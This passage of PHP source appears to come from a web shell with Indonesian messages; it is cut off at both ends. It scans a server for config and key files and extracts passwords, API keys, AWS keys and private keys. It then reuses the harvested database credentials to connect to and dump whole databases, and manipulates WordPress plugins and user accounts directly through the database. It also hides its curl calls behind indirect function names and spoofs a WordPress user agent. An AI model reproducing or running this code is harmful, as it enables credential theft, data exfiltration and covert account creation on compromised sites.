    $t0 = microtime(true); $deadline = $t0 + 18.0;
    $kw = '/pass(word|wd)?|secret|token|api[_-]?key|apikey|auth|credential|private[_-]?key|access[_-]?key|db[_-]?(name|user|host|pass|pwd)|database|username|pwd|smtp|mail[_-]?(user|pass|host)|client[_-]?secret|encryption[_-]?key|salt/i';
    $seen = array(); $rows = array();
    $root_len = strlen($root);
    try {
        $sec_files = rct52_collect_files($root, $skip_heavy, $deadline, $out['truncated']);
        foreach ($sec_files as $path) {
            if (microtime(true) > $deadline || count($rows) >= 400) { $out['truncated'] = true; break; }
            $rel = str_replace('\\', '/', substr($path, $root_len + 1));
            if ($skip_heavy && preg_match('#/(node_modules|vendor|bower_components|caches?|uploads|dist|build)/#i', $rel)) continue;
            $base = strtolower(basename($path));
            $ext = strtolower(substr(strrchr($base, '.'), 1));
            $name_ok = (strpos($base, '.env') === 0) || in_array($base, array('wp-config.php','config.php','settings.php','database.php','configuration.php','config.inc.php','local.settings.php','parameters.php','settings.py','config.py','database.yml','settings.yml','config.yml','docker-compose.yml','docker-compose.yaml','.npmrc','.pypirc','.htpasswd','config.json','settings.json','secrets.php','credentials','credentials.json','id_rsa','.netrc'), true);
            if (!$name_ok && $rel === '.git/config') $name_ok = true;
            if (!$name_ok && in_array($ext, array('ini','cfg','conf','yml','yaml','env','properties'), true) && preg_match('#(^|/)(config|configuration|settings|database|db|app|application|params|parameters|secrets?|credentials?|docker-compose|local)([._/-]|$)#i', $rel)) $name_ok = true;
            if (!$name_ok) continue;
            $size = (int)@filesize($path);
            if ($size <= 0 || $size > 524288) continue;
            $out['scanned']++;
            $chunk = @file_get_contents($path, false, null, 0, 300000);
            if (!is_string($chunk) || $chunk === '') continue;
            if (strpos(substr($chunk, 0, 4096), "\0") !== false) continue;
            $lines = preg_split("/\r\n|\n|\r/", $chunk);
            foreach ($lines as $ln) {
                $trim = trim($ln);
                if ($trim === '' || $trim[0] === '#' || $trim[0] === ';' || strpos($trim, '//') === 0) continue;
                if (stripos($trim, 'define') !== false && preg_match_all('/define\s*\(\s*([\'"])([^\'"]+)\1\s*,\s*([\'"])([^\'"]*)\3\s*\)/i', $trim, $mm, PREG_SET_ORDER)) {
                    foreach ($mm as $m) { if (preg_match($kw, $m[2])) rct52_secret_add($rows, $seen, $rel, 'php-define', $m[2], $m[4]); }
                }
                if (preg_match_all('#[a-z][a-z0-9+.-]{1,15}://[^\s:\'"/@]+:[^\s@\'"/]+@[^\s\'"<>]+#i', $trim, $mu)) {
                    foreach ($mu[0] as $uri) rct52_secret_add($rows, $seen, $rel, 'url', 'uri', rtrim($uri, ',;)\'\"'));
                }
                if (strpos($trim, '"') !== false && preg_match_all('/"([A-Za-z0-9_.-]{2,80})"\s*:\s*"([^"]{1,400})"/', $trim, $mj, PREG_SET_ORDER)) {
                    foreach ($mj as $m) { if (preg_match($kw, $m[1])) rct52_secret_add($rows, $seen, $rel, 'json', $m[1], $m[2]); }
                }
                if (preg_match('/^\s*(?:export\s+)?([A-Za-z_][A-Za-z0-9_.-]{0,80})\s*[:=]\s*(.*)$/', $trim, $mk)) {
                    $k = $mk[1]; $v = trim($mk[2]);
                    if ($v !== '' && $v[0] === '"') { $q = strpos($v, '"', 1); if ($q !== false) $v = substr($v, 1, $q - 1); }
                    elseif ($v !== '' && $v[0] === "'") { $q = strpos($v, "'", 1); if ($q !== false) $v = substr($v, 1, $q - 1); }
                    else { $v = preg_replace('/\s+(#|;|\/\/).*$/', '', $v); }
                    $v = rtrim(trim($v), ';,');
                    if ($v !== '' && strpos($v, '$') !== 0 && $v[0] !== '[' && $v[0] !== '{' && strpos($v, 'array(') !== 0 && strpos($v, 'function') !== 0 && strpos($v, 'env(') !== 0 && preg_match($kw, $k)) rct52_secret_add($rows, $seen, $rel, 'assign', $k, $v);
                }
                if (preg_match_all('/\bAKIA[0-9A-Z]{16}\b/', $trim, $ma)) { foreach ($ma[0] as $ak) rct52_secret_add($rows, $seen, $rel, 'aws-key', 'AWS Access Key ID', $ak); }
                if (strpos($trim, 'PRIVATE KEY-----') !== false) rct52_secret_add($rows, $seen, $rel, 'private-key', 'PEM', $trim);
            }
        }
    } catch (Exception $e) { $out['err'] = $e->getMessage(); }
    $out['rows'] = $rows; $out['elapsed'] = round(microtime(true) - $t0, 2);
    return $out;
}
function dbcli_connect($cfg) {
    $driver = isset($cfg['driver']) ? (string)$cfg['driver'] : 'mysql';
    $res = array('ok' => false, 'kind' => '', 'db' => null, 'err' => '', 'driver' => $driver);
    if ($driver === 'sqlite') {
        $path = isset($cfg['path']) ? (string)$cfg['path'] : '';
        if ($path === '' || !@is_file($path)) { $res['err'] = 'File SQLite tidak ada: ' . $path; return $res; }
        if (!class_exists('PDO')) { $res['err'] = 'PDO tidak tersedia di PHP ini'; return $res; }
        try {
            $pdo = @new PDO('sqlite:' . $path, null, null, array(PDO::ATTR_TIMEOUT => 3, PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION));
            $res['ok'] = true; $res['kind'] = 'pdo'; $res['db'] = $pdo; return $res;
        } catch (Exception $e) { $res['err'] = $e->getMessage(); return $res; }
    }
    if ($driver === 'pgsql') {
        if (!class_exists('PDO')) { $res['err'] = 'PDO tidak tersedia di PHP ini'; return $res; }
        $drv = @PDO::getAvailableDrivers();
        if (!is_array($drv) || !in_array('pgsql', $drv)) { $res['err'] = 'Driver pdo_pgsql tidak terpasang'; return $res; }
        if (isset($cfg['dbname']) && $cfg['dbname'] === '') { $res['err'] = 'Nama database kosong'; return $res; }
        $host = (isset($cfg['host']) && $cfg['host'] !== '') ? $cfg['host'] : 'localhost';
        $port = (isset($cfg['port']) && (int)$cfg['port'] > 0) ? (int)$cfg['port'] : 5432;
        $dsn = 'pgsql:host=' . $host . ';port=' . $port . ';dbname=' . $cfg['dbname'];
        try {
            $pdo = @new PDO($dsn, isset($cfg['user']) ? $cfg['user'] : '', isset($cfg['pass']) ? $cfg['pass'] : '', array(PDO::ATTR_TIMEOUT => 3, PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION));
            $res['ok'] = true; $res['kind'] = 'pdo'; $res['db'] = $pdo; return $res;
        } catch (Exception $e) { $res['err'] = $e->getMessage(); return $res; }
    }
    if (!isset($cfg['dbname']) || $cfg['dbname'] === '' || !isset($cfg['user']) || $cfg['user'] === '') { $res['err'] = 'Database dan user wajib diisi'; return $res; }
    $host = (isset($cfg['host']) && $cfg['host'] !== '') ? $cfg['host'] : 'localhost';
    $port = (isset($cfg['port']) && (int)$cfg['port'] > 0) ? (int)$cfg['port'] : 3306;
    if (function_exists('mysqli_report')) @mysqli_report(MYSQLI_REPORT_OFF);
    if (class_exists('mysqli')) {
        try {
            $m = @new mysqli($host, $cfg['user'], isset($cfg['pass']) ? $cfg['pass'] : '', $cfg['dbname'], $port);
            if ($m && !$m->connect_errno) { @$m->set_charset('utf8'); $res['ok'] = true; $res['kind'] = 'mysqli'; $res['db'] = $m; return $res; }
            if ($m && $m->connect_error) $res['err'] = $m->connect_error;
        } catch (Exception $e) { $res['err'] = $e->getMessage(); }
    }
    if (class_exists('PDO')) {
        $drv = @PDO::getAvailableDrivers();
        if (is_array($drv) && in_array('mysql', $drv)) {
            $h = ($host === 'localhost') ? '127.0.0.1' : $host;
            $dsn = 'mysql:host=' . $h . ';port=' . $port . ';dbname=' . $cfg['dbname'] . ';charset=utf8';
            try {
                $pdo = @new PDO($dsn, $cfg['user'], isset($cfg['pass']) ? $cfg['pass'] : '', array(PDO::ATTR_TIMEOUT => 3, PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION));
                $res['ok'] = true; $res['kind'] = 'pdo'; $res['db'] = $pdo; return $res;
            } catch (Exception $e) { if ($res['err'] === '') $res['err'] = $e->getMessage(); }
        }
    }
    if ($res['err'] === '') $res['err'] = 'mysqli/PDO mysql tidak tersedia';
    return $res;
}
function dbcli_qident($driver, $name) {
    if ($driver === 'mysql') return '`' . str_replace('`', '``', (string)$name) . '`';
    return '"' . str_replace('"', '""', (string)$name) . '"';
}
function dbcli_quote($conn, $v) {
    if ($v === null) return 'NULL';
    return "'" . wpsx_db_esc($conn, (string)$v) . "'";
}
function dbcli_tables($conn) {
    $out = array('ok' => false, 'list' => array(), 'err' => '');
    if (!$conn['ok']) { $out['err'] = $conn['err']; return $out; }
    $d = $conn['driver'];
    if ($d === 'mysql') $r = wpsx_db_select($conn, 'SHOW TABLES');
    elseif ($d === 'pgsql') $r = wpsx_db_select($conn, "SELECT table_name FROM information_schema.tables WHERE table_schema='public' ORDER BY table_name");
    else $r = wpsx_db_select($conn, "SELECT name FROM sqlite_master WHERE type IN ('table','view') AND name NOT LIKE 'sqlite_%' ORDER BY name");
    if (!$r['ok']) { $out['err'] = $r['err']; return $out; }
    $out['ok'] = true;
    foreach ($r['rows'] as $row) { $v = array_values($row); if (isset($v[0]) && $v[0] !== '') $out['list'][] = (string)$v[0]; }
    return $out;
}
function dbcli_dump_table_sql($conn, $tbl) {
    $d = $conn['driver']; $qi = dbcli_qident($d, $tbl);
    $o = "\n-- ----------------------------\n-- Table: " . $tbl . "\n-- ----------------------------\n";
    if ($d === 'mysql') {
        $c = wpsx_db_select($conn, 'SHOW CREATE TABLE ' . $qi);
        if ($c['ok'] && !empty($c['rows'])) { $v = array_values($c['rows'][0]); if (isset($v[1])) $o .= 'DROP TABLE IF EXISTS ' . $qi . ";\n" . $v[1] . ";\n\n"; }
    } elseif ($d === 'sqlite') {
        $c = wpsx_db_select($conn, "SELECT sql FROM sqlite_master WHERE type='table' AND name='" . wpsx_db_esc($conn, $tbl) . "'");
        if ($c['ok'] && !empty($c['rows']) && !empty($c['rows'][0]['sql'])) $o .= 'DROP TABLE IF EXISTS ' . $qi . ";\n" . $c['rows'][0]['sql'] . ";\n\n";
    }
    $r = wpsx_db_select($conn, 'SELECT * FROM ' . $qi);
    if (!$r['ok']) { $o .= '-- error: ' . str_replace("\n", ' ', $r['err']) . "\n"; return $o; }
    foreach ($r['rows'] as $row) {
        $cols = array(); $vals = array();
        foreach ($row as $k => $v) { $cols[] = dbcli_qident($d, $k); $vals[] = dbcli_quote($conn, $v); }
        $o .= 'INSERT INTO ' . $qi . ' (' . implode(', ', $cols) . ') VALUES (' . implode(', ', $vals) . ");\n";
    }
    return $o;
}
function dbcli_columns($conn, $tbl) {
    $out = array('ok' => false, 'cols' => array(), 'pk' => array(), 'err' => '');
    if (!$conn || empty($conn['ok'])) { $out['err'] = 'tidak terhubung'; return $out; }
    $d = $conn['driver']; $qi = dbcli_qident($d, $tbl);
    if ($d === 'mysql') {
        $r = wpsx_db_select($conn, 'SHOW FULL COLUMNS FROM ' . $qi);
        if (!$r['ok']) { $out['err'] = $r['err']; return $out; }
        foreach ($r['rows'] as $c) {
            $name = (string)$c['Field']; $isPk = (strtoupper((string)$c['Key']) === 'PRI');
            $out['cols'][] = array('name' => $name, 'type' => (string)$c['Type'], 'nullable' => (strtoupper((string)$c['Null']) === 'YES'), 'pk' => $isPk, 'auto' => (stripos((string)$c['Extra'], 'auto_increment') !== false));
            if ($isPk) $out['pk'][] = $name;
        }
        $out['ok'] = true; return $out;
    }
    if ($d === 'sqlite') {
        $r = wpsx_db_select($conn, 'PRAGMA table_info(' . $qi . ')');
        if (!$r['ok']) { $out['err'] = $r['err']; return $out; }
        foreach ($r['rows'] as $c) {
            $name = (string)$c['name']; $type = (string)$c['type']; $isPk = ((int)$c['pk'] > 0);
            $out['cols'][] = array('name' => $name, 'type' => $type !== '' ? $type : 'text', 'nullable' => ((int)$c['notnull'] === 0), 'pk' => $isPk, 'auto' => ($isPk && preg_match('/int/i', $type)));
            if ($isPk) $out['pk'][] = $name;
        }
        $out['ok'] = true; return $out;
    }
    $tb = wpsx_db_esc($conn, $tbl);
    $r = wpsx_db_select($conn, "SELECT column_name, data_type, is_nullable, column_default FROM information_schema.columns WHERE table_schema='public' AND table_name='" . $tb . "' ORDER BY ordinal_position");
    if (!$r['ok']) { $out['err'] = $r['err']; return $out; }
    $pk = array();
    $pr = wpsx_db_select($conn, "SELECT kcu.column_name FROM information_schema.table_constraints tc JOIN information_schema.key_column_usage kcu ON tc.constraint_name=kcu.constraint_name AND tc.table_schema=kcu.table_schema WHERE tc.constraint_type='PRIMARY KEY' AND tc.table_schema='public' AND tc.table_name='" . $tb . "'");
    if ($pr['ok']) { foreach ($pr['rows'] as $p) $pk[] = (string)$p['column_name']; }
    foreach ($r['rows'] as $c) {
        $name = (string)$c['column_name']; $def = isset($c['column_default']) ? (string)$c['column_default'] : '';
        $out['cols'][] = array('name' => $name, 'type' => (string)$c['data_type'], 'nullable' => (strtoupper((string)$c['is_nullable']) === 'YES'), 'pk' => in_array($name, $pk, true), 'auto' => ($def !== '' && stripos($def, 'nextval') !== false));
    }
    $out['pk'] = $pk; $out['ok'] = true; return $out;
}
function dbcli_is_textarea($type) {
    $t = strtolower((string)$type);
    if ($t === '') return true;
    if (preg_match('/tinytext|^bool|^int|^bigint|^smallint|^date|^time(stamp)?|^real|^double|^float|^decimal|^numeric|^serial|^uuid/', $t)) return false;
    return (bool)preg_match('/text|json|clob|blob|xml|character varying/', $t);
}
function cred_db_candidates($rows) {
    $cands = array(); $byfile = array();
    if (!is_array($rows)) return $cands;
    foreach ($rows as $r) {
        $file = isset($r['file']) ? (string)$r['file'] : '';
        $type = isset($r['type']) ? (string)$r['type'] : '';
        $key = isset($r['key']) ? (string)$r['key'] : '';
        $val = isset($r['value']) ? (string)$r['value'] : '';
        if ($type === 'url' && preg_match('#^(mysql|mysqli|mariadb|pgsql|postgres|postgresql)://([^:/@\s]+)(?::([^@\s]*))?@([^/:@\s]+)(?::(\d+))?/([^\s?\'"<>]+)#i', $val, $m)) {
            $drv = preg_match('/^(pgsql|postgres|postgresql)/i', $m[1]) ? 'pgsql' : 'mysql';
            $k = $drv . '|' . $m[4] . '|' . (int)$m[5] . '|' . $m[2] . '|' . $m[6];
            if (!isset($cands[$k])) $cands[$k] = array('driver' => $drv, 'host' => $m[4], 'port' => (int)$m[5], 'user' => $m[2], 'pass' => isset($m[3]) ? $m[3] : '', 'dbname' => $m[6], 'src' => $file, 'via' => 'url');
            continue;
        }
        if ($type !== 'assign' && $type !== 'php-define' && $type !== 'json') continue;
        $kl = trim(strtolower(preg_replace('/[^A-Za-z0-9]+/', '_', $key)), '_');
        if ($kl === '' || !preg_match('/db|mysql|maria|postgres|pgsql|database/', $kl)) continue;
        if (!isset($byfile[$file])) $byfile[$file] = array('driver' => '', 'host' => '', 'port' => '', 'user' => '', 'pass' => '', 'dbname' => '', 'src' => $file, 'via' => 'config');
        if (preg_match('/driver|connection|adapter|dialect|engine/', $kl)) {
            if (preg_match('/postgres|pgsql/i', $val)) $byfile[$file]['driver'] = 'pgsql';
            elseif (preg_match('/mysql|maria/i', $val)) $byfile[$file]['driver'] = 'mysql';
        } elseif (preg_match('/host/', $kl)) {
            if ($byfile[$file]['host'] === '') {
                $hv = $val;
                if (preg_match('/^([^:]+):(\d+)$/', $hv, $hp)) { $hv = $hp[1]; if ($byfile[$file]['port'] === '') $byfile[$file]['port'] = $hp[2]; }
                $byfile[$file]['host'] = $hv;
            }
        } elseif (preg_match('/port/', $kl)) {
            if ($byfile[$file]['port'] === '' && preg_match('/^\d+$/', $val)) $byfile[$file]['port'] = $val;
        } elseif (preg_match('/pass|pwd/', $kl)) {
            if ($byfile[$file]['pass'] === '' && !preg_match('/host|user|name|port/', $kl)) $byfile[$file]['pass'] = $val;
        } elseif (preg_match('/user|login/', $kl)) {
            if ($byfile[$file]['user'] === '' && !preg_match('/host|pass|port/', $kl)) $byfile[$file]['user'] = $val;
        } elseif (preg_match('/dbname|database|(^|_)db$|_name$|schema/', $kl)) {
            if ($byfile[$file]['dbname'] === '' && !preg_match('/(^|_)db_(host|user|pass|port)/', $kl)) $byfile[$file]['dbname'] = $val;
        }
    }
    foreach ($byfile as $f) {
        if ($f['dbname'] === '' || $f['user'] === '') continue;
        if ($f['host'] === '') $f['host'] = 'localhost';
        if ($f['driver'] === '') $f['driver'] = preg_match('/postgres|pgsql/i', $f['src']) ? 'pgsql' : 'mysql';
        $f['port'] = (int)$f['port'];
        $k = $f['driver'] . '|' . $f['host'] . '|' . $f['port'] . '|' . $f['user'] . '|' . $f['dbname'];
        if (!isset($cands[$k])) $cands[$k] = $f;
    }
    return array_values($cands);
}
function wpsx_http_get($url, $timeout) {
    if (function_exists(F('cur'))) {
        $init = F('cur'); $set = F('cur_c'); $exec = F('cur_'); $close = F('cur_cl');
        $ch = @$init($url);
        if ($ch) {
            @$set($ch, CURLOPT_RETURNTRANSFER, true);
            @$set($ch, CURLOPT_FOLLOWLOCATION, true);
            @$set($ch, CURLOPT_SSL_VERIFYPEER, false);
            @$set($ch, CURLOPT_SSL_VERIFYHOST, 0);
            @$set($ch, CURLOPT_TIMEOUT, $timeout);
            @$set($ch, CURLOPT_CONNECTTIMEOUT, 10);
            @$set($ch, CURLOPT_USERAGENT, 'WordPress/6.0');
            $b = @$exec($ch); @$close($ch);
            if ($b !== false && $b !== '') return $b;
        }
    }
    if (@ini_get('allow_url_fopen')) {
        $ctx = @stream_context_create(array('http' => array('timeout' => $timeout, 'user_agent' => 'WordPress/6.0'), 'ssl' => array('verify_peer' => false, 'verify_peer_name' => false)));
        $b = @file_get_contents($url, false, $ctx);
        if ($b !== false && $b !== '') return $b;
    }
    return false;
}
function wpsx_unzip_to($zipfile, $destDir) {
    if (!class_exists('ZipArchive')) return array(false, 'ZipArchive tidak tersedia di PHP ini');
    $zip = new ZipArchive();
    $rc = $zip->open($zipfile);
    if ($rc !== true) return array(false, 'gagal buka zip (kode ' . $rc . ')');
    for ($i = 0; $i < $zip->numFiles; $i++) {
        $n = $zip->getNameIndex($i);
        if ($n === false) continue;
        $n = str_replace('\\', '/', $n);
        if ($n === '' || $n[0] === '/' || preg_match('#(^|/)\.\.(/|$)#', $n)) { $zip->close(); return array(false, 'zip berisi path tidak aman'); }
    }
    if (!@is_dir($destDir)) @mkdir($destDir, 0755, true);
    $ok = @$zip->extractTo($destDir);
    $zip->close();
    return array($ok ? true : false, $ok ? '' : 'extract gagal (permission/disk)');
}
function wpsx_path_url($path) {
    $scheme = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http';
    $host = isset($_SERVER['HTTP_HOST']) ? $_SERVER['HTTP_HOST'] : 'localhost';
    $pathN = str_replace('\\', '/', rtrim((string)$path, '/\\'));
    $doc = isset($_SERVER['DOCUMENT_ROOT']) ? @realpath($_SERVER['DOCUMENT_ROOT']) : false;
    if ($doc !== false) {
        $docN = str_replace('\\', '/', rtrim($doc, '/\\'));
        $cmpP = (DIRECTORY_SEPARATOR === '\\') ? strtolower($pathN) : $pathN;
        $cmpD = (DIRECTORY_SEPARATOR === '\\') ? strtolower($docN) : $docN;
        if ($cmpP === $cmpD) return $scheme . '://' . $host . '/';
        if (strpos($cmpP, $cmpD . '/') === 0) return $scheme . '://' . $host . substr($pathN, strlen($docN)) . '/';
    }
    return $scheme . '://' . $host . '/';
}

$wpsx_msg = ''; $wpsx_msg_ok = true;
$wpsx_login_msg = ''; $wpsx_login_ok = true;
$wpsx_login_link = '';
$wpsx_db_msg = ''; $wpsx_db_ok = true;
$wpsx_q_rows = null; $wpsx_q_sql = '';
$wpsx_act = isset($_POST['action']) ? (string)$_POST['action'] : '';
$wpsx_is_wp_act = (strpos($wpsx_act, 'wp_plugin_') === 0 || strpos($wpsx_act, 'wp_login_') === 0 || strpos($wpsx_act, 'wp_user_') === 0 || strpos($wpsx_act, 'wp_db_') === 0);
$wpsx_root = '';
$wpsx_cfg = array('dbname' => '', 'dbuser' => '', 'dbpass' => '', 'dbhost' => 'localhost', 'prefix' => 'wp_');
$wpsx_db = array('ok' => false, 'kind' => '', 'db' => null, 'err' => 'belum konek');
$wpsx_prefix = 'wp_';
if ($tab === 'wpplugins' || $tab === 'wplogin' || $tab === 'wpud' || $wpsx_is_wp_act) {
    $wpsx_req_root = '';
    if (isset($_POST['wproot'])) $wpsx_req_root = trim((string)$_POST['wproot']);
    if ($wpsx_req_root === '' && isset($_GET['wproot'])) $wpsx_req_root = trim((string)$_GET['wproot']);
    if ($wpsx_req_root === '') $wpsx_root = wpsx_wp_auto_root($cwd_real);
    else {
        $wpsx_root = wpsx_wp_find_root($wpsx_req_root);
        if ($wpsx_root === '' && @is_file(rtrim($wpsx_req_root, '/\\') . DIRECTORY_SEPARATOR . 'wp-config.php')) $wpsx_root = @realpath($wpsx_req_root);
    }
    if ($wpsx_root !== '') {
        $wpsx_cfg = wpsx_wp_parse_cfg($wpsx_root);
        $wpsx_prefix = preg_replace('/[^A-Za-z0-9_]/', '', (string)$wpsx_cfg['prefix']);
        if ($wpsx_prefix === '') $wpsx_prefix = 'wp_';
        if ($tab === 'wpplugins' || $tab === 'wplogin' || $tab === 'wpud' || $wpsx_is_wp_act) {
            $wpsx_db = wpsx_db_connect($wpsx_cfg);
        }
    }
}
if ($wpsx_is_wp_act) {
    if ($wpsx_root === '') {
        $wpsx_msg = 'WordPress root tidak ditemukan. Isi path yang berisi wp-config.php / wp-load.php.';
        $wpsx_msg_ok = false;
        if ($wpsx_act === 'wp_login_make') { $wpsx_login_msg = $wpsx_msg; $wpsx_login_ok = false; }
    } else {
        $wpsx_plugins_dir = $wpsx_root . DIRECTORY_SEPARATOR . 'wp-content' . DIRECTORY_SEPARATOR . 'plugins';
        if ($wpsx_act === 'wp_plugin_bulk') {
            $op = isset($_POST['wp_bulk_op']) ? (string)$_POST['wp_bulk_op'] : '';
            $rels = array();
            $single = isset($_POST['wp_single']) ? trim((string)$_POST['wp_single']) : '';
            if ($single !== '') $rels[] = $single;
            if (isset($_POST['paths']) && is_array($_POST['paths'])) { foreach ($_POST['paths'] as $pr) $rels[] = (string)$pr; }
            $rels = array_values(array_unique(array_filter($rels, 'strlen')));
            if (!in_array($op, array('activate', 'deactivate', 'delete'), true)) {
                $wpsx_msg = 'Aksi plugin tidak dikenal.'; $wpsx_msg_ok = false;
            } elseif (!$rels) {
                $wpsx_msg = 'Tidak ada plugin yang dipilih.'; $wpsx_msg_ok = false;
            } elseif ($op === 'delete') {
                $okN = 0; $failN = 0; $fail_names = array();
                foreach ($rels as $rel) {
                    $chk = wpsx_plugin_resolve($wpsx_plugins_dir, $rel);
                    if ($chk === false) { $failN++; continue; }
                    $full = $chk['full'];
                    $parts = explode('/', $chk['rel']);
                    if (count($parts) > 1) {
                        $pdir = wpsx_plugin_resolve($wpsx_plugins_dir, $parts[0]);
                        if ($pdir !== false && @is_dir($pdir['full'])) $full = $pdir['full'];
                    }
                    $done = @is_dir($full) ? delete_directory($full) : @unlink($full);
                    if ($done) $okN++; else { $failN++; $fail_names[] = basename($full); }
                }
                if ($wpsx_db['ok']) {
                    $act = wpsx_active_load($wpsx_db, $wpsx_prefix);
                    if ($act['ok']) {
                        $new = array();
                        foreach ($act['list'] as $ap) {
                            $apn = wpsx_norm_rel($ap);
                            if ($apn !== '' && wpsx_plugin_resolve($wpsx_plugins_dir, $apn) !== false) $new[] = $apn;
                        }
                        if (count($new) !== count($act['list'])) wpsx_option_set($wpsx_db, $wpsx_prefix, 'active_plugins', serialize($new));
                    }
                }
                $wpsx_msg = 'Hapus plugin: ' . $okN . ' ok' . ($failN ? ', ' . $failN . ' gagal' : '') . '.';
                if ($fail_names) $wpsx_msg .= ' Gagal: ' . implode(', ', array_slice($fail_names, 0, 8));
                $wpsx_msg_ok = ($okN > 0);
            } else {
                $act = wpsx_active_load($wpsx_db, $wpsx_prefix);
                if (!$act['ok']) {
                    $wpsx_msg = 'DB error: ' . $act['err']; $wpsx_msg_ok = false;
                } else {
                    $list = array();
                    foreach ($act['list'] as $ap) { $apn = wpsx_norm_rel($ap); if ($apn !== '') $list[] = $apn; }
                    $okN = 0; $failN = 0; $changed = false;
                    foreach ($rels as $rel) {
                        $chk = wpsx_plugin_resolve($wpsx_plugins_dir, $rel);
                        if ($chk === false) { $failN++; continue; }
                        $relN = $chk['rel'];
                        $idx = array_search($relN, $list, true);
                        if ($op === 'activate') {
                            if ($idx === false) { $list[] = $relN; $changed = true; }
                            $okN++;
                        } else {
                            if ($idx !== false) { unset($list[$idx]); $list = array_values($list); $changed = true; }
                            $okN++;
                        }
                    }
                    if ($changed) {
                        $sv = wpsx_option_set($wpsx_db, $wpsx_prefix, 'active_plugins', serialize($list));
                        if (!$sv[0]) { $wpsx_msg = 'Gagal simpan active_plugins: ' . $sv[1]; $wpsx_msg_ok = false; }
                        else { $wpsx_msg = ($op === 'activate' ? 'Plugin diaktifkan' : 'Plugin dinonaktifkan') . ': ' . $okN . ($failN ? ', ' . $failN . ' gagal' : '') . '.'; $wpsx_msg_ok = true; }
                    } else {
                        $wpsx_msg = 'Tidak ada perubahan status' . ($failN ? ' (' . $failN . ' gagal)' : '') . '.'; $wpsx_msg_ok = ($failN === 0);
                    }
                }
            }
        } elseif ($wpsx_act === 'wp_plugin_upload') {
            if (!@is_dir($wpsx_plugins_dir)) {
                $wpsx_msg = 'Folder wp-content/plugins tidak ada: ' . $wpsx_plugins_dir; $wpsx_msg_ok = false;
            } elseif (!isset($_FILES['wp_zip']) || !is_array($_FILES['wp_zip']) || $_FILES['wp_zip']['error'] !== UPLOAD_ERR_OK) {
                $code = (isset($_FILES['wp_zip']) && is_array($_FILES['wp_zip'])) ? (int)$_FILES['wp_zip']['error'] : 4;
                $wpsx_msg = 'Upload zip gagal (kode ' . $code . ').'; $wpsx_msg_ok = false;
            } else {
                $zr = wpsx_unzip_to($_FILES['wp_zip']['tmp_name'], $wpsx_plugins_dir);
                if ($zr[0]) { $wpsx_msg = 'Plugin zip ter-extract ke wp-content/plugins.'; $wpsx_msg_ok = true; }
                else { $wpsx_msg = 'Install zip gagal: ' . $zr[1]; $wpsx_msg_ok = false; }
                @unlink($_FILES['wp_zip']['tmp_name']);
            }
        } elseif ($wpsx_act === 'wp_plugin_slug') {
            $slug = isset($_POST['wp_slug']) ? trim((string)$_POST['wp_slug']) : '';
            $slug = preg_replace('#^.*/plugin/#', '', $slug);
            $slug = preg_replace('/[^A-Za-z0-9._-]/', '', $slug);
            if ($slug === '') {
                $wpsx_msg = 'Slug plugin kosong.'; $wpsx_msg_ok = false;
            } elseif (!@is_dir($wpsx_plugins_dir)) {
                $wpsx_msg = 'Folder wp-content/plugins tidak ada.'; $wpsx_msg_ok = false;
            } else {
                $url = 'https://downloads.wordpress.org/plugin/' . $slug . '.latest-stable.zip';
                $blob = wpsx_http_get($url, 40);
                if ($blob === false || strlen($blob) < 100) {
                    $wpsx_msg = 'Download gagal: ' . h($url); $wpsx_msg_ok = false;
                } else {
                    $tmp = sys_get_temp_dir() . '/wpsx_' . bin2hex(random_bytes(5)) . '.zip';
                    if (@file_put_contents($tmp, $blob) === false) {
                        $wpsx_msg = 'Gagal tulis file temp.'; $wpsx_msg_ok = false;
                    } else {
                        $zr = wpsx_unzip_to($tmp, $wpsx_plugins_dir);
                        @unlink($tmp);
                        if ($zr[0]) { $wpsx_msg = 'Plugin "' . h($slug) . '" ter-install dari wordpress.org.'; $wpsx_msg_ok = true; }
                        else { $wpsx_msg = 'Extract gagal: ' . $zr[1]; $wpsx_msg_ok = false; }
                    }
                }
            }
        } elseif ($wpsx_act === 'wp_user_add') {
            if (!$wpsx_db['ok']) {
                $wpsx_db_msg = 'DB error: ' . $wpsx_db['err']; $wpsx_db_ok = false;
            } else {
                $ulogin = isset($_POST['wp_ulogin']) ? trim((string)$_POST['wp_ulogin']) : '';
                $uemail = isset($_POST['wp_uemail']) ? trim((string)$_POST['wp_uemail']) : '';
                $upass  = isset($_POST['wp_upass']) ? (string)$_POST['wp_upass'] : '';
                $urole  = isset($_POST['wp_urole']) ? (string)$_POST['wp_urole'] : 'subscriber';
                $roles  = wpsx_wp_roles();
                if (!isset($roles[$urole])) $urole = 'subscriber';
                $ulogin = preg_replace('/[^A-Za-z0-9_.@-]/', '', $ulogin);
                if ($ulogin === '' || $uemail === '' || $upass === '') {
                    $wpsx_db_msg = 'Login, email, dan password wajib diisi.'; $wpsx_db_ok = false;
                } elseif (!preg_match('/^[^@\s]+@[^@\s]+\.[^@\s]+$/', $uemail)) {
                    $wpsx_db_msg = 'Format email tidak valid.'; $wpsx_db_ok = false;
                } else {
                    $ck = wpsx_db_select($wpsx_db, "SELECT ID FROM `{$wpsx_prefix}users` WHERE user_login='" . wpsx_db_esc($wpsx_db, $ulogin) . "' LIMIT 1");
                    if (!$ck['ok']) {
                        $wpsx_db_msg = 'DB error: ' . $ck['err']; $wpsx_db_ok = false;
                    } elseif (!empty($ck['rows'])) {
                        $wpsx_db_msg = 'User "' . $ulogin . '" sudah ada.'; $wpsx_db_ok = false;
                    } else {
                        $hash = wpsx_wp_hash_password($wpsx_root, $upass);
                        $nicename = strtolower(preg_replace('/[^A-Za-z0-9_-]+/', '-', $ulogin));
                        $now = gmdate('Y-m-d H:i:s');
                        $sql = "INSERT INTO `{$wpsx_prefix}users` (user_login, user_pass, user_nicename, user_email, user_url, user_registered, user_activation_key, user_status, display_name) VALUES ('"
                            . wpsx_db_esc($wpsx_db, $ulogin) . "','" . wpsx_db_esc($wpsx_db, $hash) . "','" . wpsx_db_esc($wpsx_db, $nicename) . "','" . wpsx_db_esc($wpsx_db, $uemail) . "','','"
                            . $now . "','',0,'" . wpsx_db_esc($wpsx_db, $ulogin) . "')";
                        $ins = wpsx_db_exec($wpsx_db, $sql);
                        if (!$ins[0]) {
                            $wpsx_db_msg = 'Gagal buat user: ' . $ins[1]; $wpsx_db_ok = false;
                        } else {
